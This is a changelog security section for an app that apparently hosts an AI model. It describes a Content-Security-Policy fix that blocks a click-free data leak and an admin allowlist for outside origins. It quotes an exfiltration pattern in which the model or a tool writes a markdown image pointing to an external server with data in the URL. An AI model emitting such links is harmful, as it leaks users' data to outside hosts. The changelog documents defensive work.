### Security

- **Egress CSP enforced by default (fix for the click-free data leak through image/link, T2).** The app's
  `Content-Security-Policy` header now includes `img-src`, `font-src`, `style-src`, `media-src`, `connect-src` and
  `frame-src`, besides `report-uri`/`report-to`: the browser only loads resources from the app itself (plus `data:` and `blob:`),
  so `![x](https://servidor-externo/?d=<dados>)` written by the model or by a tool no longer makes the request.
  The iframes of slides, documents and previews inherit the same policy. Blocked violations reach the
  `csp_violation` log (disposition `enforce`).
- **External origins allowed, without a redeploy.** An admin lists `https` origins in `app_settings.external_asset_origins`
  (`GET`/`PUT /api/admin/egress/settings`, audited as `egress.settings`; takes effect within 15 s on all replicas), and
  `EXTERNAL_ASSET_ORIGINS` in `app.yaml` sets a floor. They open only images, fonts and styles, never `connect-src`,
  `media-src` or `frame-src`. The header never waits for the database: it uses the cached value (or the environment floor) and keeps the
  last good value if the read fails. `/api/me` returns `externalAssetOrigins`.
- **How to roll back.** `CSP_EGRESS=report` in `app.yaml` (same build, new deploy) removes the egress directives from the
  applied header; only Report-Only observes. A design system that depends on a remote font or image must have the origin allowed by
  an admin. `client/dist` will be rebuilt in release 2.0.0 (the Google Fonts link in the published `index.html` would be
  blocked by `style-src`/`font-src`).
- **QA review (T2).** Only the exact text `report` in `CSP_EGRESS` turns the egress CSP off (`REPORT`, ` Report ` or
  typos keep enforcing), with a warning at boot when the value is anything else. The `csp_violation` logs no longer
  carry the page path (only `about:srcdoc`/`about:blank`), just the directive, the blocked origin and the disposition.
